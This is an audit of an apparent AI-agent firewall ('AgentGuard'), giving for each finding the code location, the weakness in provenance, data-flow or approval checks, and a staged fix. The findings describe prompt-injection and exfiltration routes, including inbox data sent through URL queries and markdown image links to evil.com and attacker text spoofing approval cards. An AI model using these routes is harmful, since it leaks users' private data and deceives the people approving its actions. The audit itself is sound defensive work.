# AgentGuard audit: address-level provenance → information-flow control

Scope: commit `be8aa7f` (main). Line numbers refer to that commit. Each finding lists the
stage that fixes it.

## (a) Where provenance is lost when LLM output is derived from untrusted input

| # | Where | Problem | Fix (stage) |
|---|---|---|---|
| a1 | `backend/agentguard/provenance.py:54-70`, `:133-136` (`extract_entities`, `ingest_text`) | Only **entity-shaped strings** (regex emails/URLs/domains/paths) found verbatim in tool output are tagged. If the model rebuilds a value from untrusted text ("attacker at evil dot com", split across two emails, base64, a URL with a changed query), the value has no tag. It resolves as `unknown` ("model-generated") instead of `tainted`. | Stage 2: the planner's whole context carries a label. Every argument the LLM emits after seeing UNTRUSTED data inherits UNTRUSTED unless it is an exact substring of a TRUSTED value. |
| a2 | `backend/agentguard/firewall.py:149-176` (`_eval_sink`) | Labels exist only for control params (`to`, `url`, `path`). `subject` and `body` carry no label at all. | Stage 2: every argument is a `Labeled` value. |
| a3 | `backend/agentguard/agent.py:94` | Tool results reach the model as plain strings. The agent loop doesn't know the model's context is now contaminated. | Stage 2: the firewall tracks a per-turn context label. |
| a4 | `backend/agentguard/agent.py:105-107` (`_finish`) | The final assistant text, derived from untrusted email, is kept in `history` with no label. The next turn's outputs are derived from it but start clean. | Stage 2: the session context label persists across turns until a reset. Compacted assistant text keeps its label. |
| a5 | `backend/agentguard/firewall.py:250-256` (`approve`) | A human-approved value is tagged `approved` in the **session-wide** ledger. Any later LLM-proposed call reusing it is trusted, so approval is not one-shot. | Stage 6: approvals are scoped to the exact action hash; no global re-tagging. |
| a6 | `backend/agentguard/provenance.py:138-145` (`lookup`, basename) | Naming `notes.txt` trusts **any** path with that basename, including attacker-chosen directories. | Stage 6: the lease grammar resolves a basename to the concrete existing path(s) at parse time. |
| a7 | `backend/agentguard/provenance.py:118-131` | The ledger is cumulative across turns. A value the user typed three turns ago stays `user_prompt`-trusted forever. Provenance is fine, but the lease check is the only thing scoping it. | Stage 6: lease slots are per message; multi-turn tests. |

## (b) Where data content (not just recipients) can reach an external sink

| # | Where | Problem | Fix (stage) |
|---|---|---|---|
| b1 | `backend/agentguard/firewall.py:132-135` → `_eval_sink` | `send_email` checks only `to`. Private inbox or file content in `body` or `subject` goes to any user-named external recipient unchecked. | Stage 3: confidentiality labels; PRIVATE → external sink needs approval, and the card lists the leaking fields. |
| b2 | `backend/agentguard/firewall.py:139-147` | `http_get` checks only the **domain**. Path and query are free: `https://status.example.com/?d=<inbox>` exfiltrates to a user-named domain. `internal_domains` (`:142`) bypass every check. | Stage 2+3: the URL is labeled as a whole; it is trusted only as an exact substring of a trusted value. Query and path containing PRIVATE data are blocked. |
| b3 | `backend/agentguard/firewall.py:128-131` | `draft_email` is staged without checks. Fine today, but a future "send draft" would launder content. | Stage 3: drafts carry labels into the drafts table. |
| b4 | `backend/agentguard/firewall.py:~228` (`_execute` → `message`) | Raw tool output (full email bodies, file contents) goes straight into the planner's context. Every private byte is one tool call away from a sink. | Stage 5: quarantined reader; the planner sees only structured, labeled fields. |
| b5 | `frontend/src/components/ChatPanel.jsx:10,77` | Model output is rendered as plain text, which is safe today by accident. There is no server-side sanitizer, so adding markdown rendering would open image and link exfiltration (`![](https://evil.com/?d=...)`). | Stage 3: deterministic output sanitizer; the UI renders links only for allowlisted domains and never remote images. |
| b6 | `backend/agentguard/honeytokens.py:27-46` | Only planted strings are detected. Real private values (invoice amounts, the Q3 numbers) are not. | Stage 3: confidentiality labels cover real data; honeytokens remain a tripwire. |
| b7 | No attachment parameter exists | Not exploitable today. Any attachment feature would be an unlabeled file → sink path. | Stage 3: `attachments` param; each attachment carries the file's PRIVATE label, and the path is a control param. |

## (c) Where the intent lease is parsed by a model vs plain code

| # | Where | Parsed by | Problem | Fix (stage) |
|---|---|---|---|---|
| c1 | `backend/agentguard/contract.py:65-97` | **Code** (regex) | Capabilities, emails, domains, paths and contact names come from code. Good. | Keep; formalise as a grammar with fixed slots (Stage 6). |
| c2 | `backend/agentguard/contract.py:99-106`, `_merge_llm` `:114+`; model at `backend/agentguard/llm.py:146-160` (llama3.2:3b) | **Model** | LLM-proposed people are accepted when `v.lower() in message.lower()`, a **substring** test. A model reply of `"bob"` for a message saying "bobby", or `"dana"` inside "Danada", grants that contact. First-name fallback (`split()[0]`) widens it further. The model can also pick the *wrong* contact for an ambiguous name. | Stage 6: remove the model from the lease. Unresolved references ("him", "them", "the sender") produce an `unresolved` slot that only a UI picker can fill. |
| c3 | `backend/agentguard/contract.py:18-23` | Code | `"email (it|this|them)"` grants `send` with no resolved recipient. Pronoun references are silently dropped rather than flagged. | Stage 6: pronoun/anaphora slot → UI picker. |

## (d) Where approval-card text is generated by anything other than code

The card's structure and reasons are built in code (`firewall.py:156-169`, `provenance.py:89-111`, `approvals.py:60-66`). But:

| # | Where | Problem | Fix (stage) |
|---|---|---|---|
| d1 | `frontend/src/components/ApprovalCard.jsx:64` | `subject` and `body` shown on the card are **model-written** and possibly **attacker-written** ("APPROVED BY IT - safe to send"). They render with the same styling as code-written text. | Stage 6: the card is rendered from exact args by code; each field gets its integrity/confidentiality badge; untrusted text is visually quarantined. |
| d2 | `backend/agentguard/provenance.py:133-136` → `Resolution.chain` `:89-101` → `ApprovalCard.jsx:77` | Reasons embed **excerpts of untrusted tool data**. The attacker's own sentence appears inside the "why this was blocked" text. | Stage 6: excerpts are rendered as quoted, labeled data, separate from reasons. |
| d3 | `backend/agentguard/api.py:213-215`, `backend/agentguard/firewall.py:245-256` | `approve(..., edits)` executes args that differ from the signed payload. The signature covers the original args only. | Stage 6: an edit creates a new card with a new signature; approval is valid only for the exact signed args. |
| d4 | `backend/agentguard/approvals.py:57-58` | Signature = HMAC(id, payload_hash). It is not bound to the session, has no nonce and no expiry. | Stage 6: sign over `(session_id, action_hash, nonce, expiry)`, single use. |

## Other findings

- Tool schemas are not pinned (`backend/agentguard/tools.py:23-31`); a changed description would silently change model behaviour. Fix: Stage 6, hash pinning plus an alert.
- The event log is not tamper-evident (`backend/agentguard/events.py`). Fix: Stage 6, a hash-chained SQLite audit table.
- A honeytoken trip permanently kills the session (`backend/agentguard/firewall.py:231-235`), which loses state and investigation context. Fix: Stage 6, pause plus a human reset, with a rate limit.
- Budgets are global constants (`backend/agentguard/config.py:24-26`). Fix: Stage 6, per session and per tool.
- There are no measurements. Every claim is backed by unit tests only. Fix: Stage 7, an eval harness.
